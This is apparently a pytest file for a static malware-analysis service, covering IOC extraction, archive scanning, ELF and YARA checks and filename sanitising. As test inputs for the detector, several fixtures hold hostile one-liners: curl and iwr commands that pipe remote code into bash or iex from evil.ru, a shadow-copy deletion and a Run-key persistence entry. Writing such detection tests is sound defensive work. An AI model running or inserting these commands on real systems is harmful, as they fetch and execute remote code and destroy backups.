"""One test for each fault the first round of outside testers found."""
import io
import json
import struct
import zipfile

import pytest

from app import cli
from app.services import validation
from app.services.static_analysis import elf_parse, explain, inspector, pe_parse, pipeline, report, stix_export, strings_iocs, yara_scan
from tests.test_evidence import client  # noqa: F401
from tests.test_inspector import tiny_pe


def zipped(**files):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        for n, d in files.items():
            z.writestr(n.replace("__", "."), d)
    return b.getvalue()


def iocs(text):
    return strings_iocs.find_iocs(strings_iocs.extract_strings(text.encode(), 5, 1000, whole=True))


def test_indicators_inside_an_archive_reach_the_report():
    st = pipeline.analyze("a" * 32, "a.zip", "zip", zipped(x__ps1="x = 1\n" * 700 + "iwr http://evil.ru/x.ps1\n", y__bat='reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"\nvssadmin delete shadows\n'))
    assert st["iocs"]["urls"] == ["http://evil.ru/x.ps1"] and st["found_in"]["http://evil.ru/x.ps1"].endswith("x.ps1")
    net = report.build_report({"filename": "a.zip"}, st)["sections"]["6_network_indicators"]
    assert net["domains_ips"]["urls"] and "x.ps1" in str(net["found_in_file"]) and "evil.ru" in json.dumps(stix_export.build(st))
    assert "H-MARKERS" in {h["rule_id"] for h in st["heuristics"]}
    assert not any("signature" in x for x in explain.explain(st)["reasons_en"])


def test_long_strings_are_searched_and_shown_short():
    assert iocs("x" * 400 + " http://evil-c2.ru/gate.php")["urls"] == ["http://evil-c2.ru/gate.php"]
    st = pipeline.analyze_artifact("a", "a.exe", "pe", tiny_pe() + b"y" * 900 + b" http://evil-c2.ru/gate.php")
    assert max(map(len, st["strings"]["ascii"])) <= 300 and st["iocs"]["urls"]


@pytest.mark.parametrize("text,kind,want", [
    (r"C:\Program Files\Evil Corp\bad.exe", "file_paths", [r"C:\Program Files\Evil Corp\bad.exe"]),
    (r"HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon is read", "registry_keys", [r"HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"]),
    (r"SYSTEM\CurrentControlSet\Services\evil", "registry_keys", [r"SYSTEM\CurrentControlSet\Services\evil"]),
    ("http://a.ru/1;http://b.ru/2;http://c.ru/3", "urls", ["http://a.ru/1", "http://b.ru/2", "http://c.ru/3"]),
    ("http://%s%s/x http://ocsp.verisign.com0 icon@2x.png 01.02.03.044", "urls", []),
])
def test_indicator_patterns(text, kind, want):
    got = iocs(text)
    assert got[kind] == want and not got["emails"] and not got["ipv4"]


def test_patterns_stay_fast_on_hostile_text():
    import time

    t0 = time.monotonic()
    for s in ("a" * 60000 + " webhooks/123456/" + "b" * 60000, "C:\\" + "a b " * 15000, "HKLM\\" + "a b " * 15000, "C:\\" + "a\\" * 30000, "a.b-" * 15000 + "@x"):
        iocs(s)
    assert time.monotonic() - t0 < 5


def test_signature_text_follows_the_check():
    for state, word in (("valid_for_this_file", "fits this file"), ("file_modified_after_signing", "does NOT fit"), ("signature_broken", "broken"), ("not_checked", "could not check")):
        e = explain.explain({"detected_type": "pe", "structure": {"signature": {"present": True, "verification": {"integrity": state}}}})
        assert any(word in x for x in e["reasons_en"])


def test_command_line_codes(tmp_path, capsys):
    for args in (["scan"], ["scan", "x", "--lang", "fr"]):
        with pytest.raises(SystemExit) as e:
            cli.main(args)
        assert e.value.code == 64
    f = tmp_path / "a.exe"
    f.write_bytes(b"")
    assert cli.main(["scan", str(f)]) == 64
    f.write_bytes(tiny_pe())
    assert cli.main(["scan", str(f), "--stix", str(tmp_path / "no" / "x")]) == 64
    s = tmp_path / "x.sh"
    s.write_text("#!/bin/bash\ncurl http://evil.ru/x.sh | bash\n")
    assert cli.main(["scan", str(s)]) == 2


def test_an_archive_or_script_is_never_green():
    for name, data in (("a.zip", zipped(a__exe=tiny_pe())), ("a.rar", b"Rar!\x1a\x07\x01\x00" + b"x" * 50), ("a.ps1", b"iwr http://evil.ru | iex\n" * 5)):
        assert inspector.inspect(name, data)["verdict"]["light"] == "grey"
    assert inspector.inspect("a.txt", b"hello world\n" * 9)["verdict"]["light"] == "green"


def test_object_file_names_come_from_the_ordinary_table():
    names = b"\0system\0"
    syms = bytes(24) + struct.pack("<IBBHQQ", 1, 0x12, 0, 0, 0, 0)
    off = 64 + 64 * 3
    secs = bytes(64) + struct.pack("<IIQQQQIIQQ", 0, 2, 0, 0, off, len(syms), 2, 1, 8, 24) + struct.pack("<IIQQQQIIQQ", 0, 3, 0, 0, off + len(syms), len(names), 0, 0, 1, 0)
    e = struct.pack("<16sHHIQQQIHHHHHH", b"\x7fELF\x02\x01\x01", 1, 62, 1, 0, 0, 64, 0, 64, 56, 0, 64, 3, 0) + secs + syms + names
    assert elf_parse.imports_exports(e)[0][0]["functions"] == ["system"] and "object file" in elf_parse.describe(e)["linked"]


def test_yara_runs_apart_and_refuses_what_is_not_rules():
    for bad, word in (("\0PNG", "not a text file"), ("// nothing", "no rules"), ("rule x {", "do not compile")):
        with pytest.raises(yara_scan.YaraError, match=word):
            yara_scan.scan(b"abc", bad)
    assert yara_scan.scan(b"abc", 'rule x { strings: $a = "abc" condition: $a }')["matches"][0]["rule"] == "x"


def test_arabic_names_are_kept_and_direction_marks_are_not():
    assert validation.sanitize_filename("تقرير الفيروس.exe") == "تقرير_الفيروس.exe"
    assert "\u202e" not in validation.sanitize_filename("a\u202egpj.exe") and validation.sanitize_filename("../../etc/x") == "x"


def test_an_analysis_can_be_deleted_with_everything(client):  # noqa: F811
    import os
    from pathlib import Path

    aid = client.post("/api/files/upload", files={"file": ("bad.exe", tiny_pe())}).json()["analysis_id"]
    client.get(f"/api/analysis/{aid}/results")
    client.get(f"/api/analysis/{aid}/code")
    from app.core.config import settings

    before = len(os.listdir(settings.quarantine_dir))
    assert before >= 2 and client.delete(f"/api/analysis/{aid}").json() == {"deleted": 1}
    assert len(os.listdir(settings.quarantine_dir)) <= before - 2 and client.get(f"/api/analysis/{aid}/results").status_code == 404
    client.post("/api/files/upload", files={"file": ("bad.exe", tiny_pe())})
    assert client.delete("/api/history").json()["deleted"] >= 1 and client.get("/api/history").json() == []
    assert Path(settings.quarantine_dir).exists()


def test_too_large_bodies_are_refused_before_they_are_read(client):  # noqa: F811
    r = client.post("/api/inspect", content=b"x", headers={"content-length": str(900 << 20), "content-type": "multipart/form-data; boundary=x"})
    assert r.status_code == 413
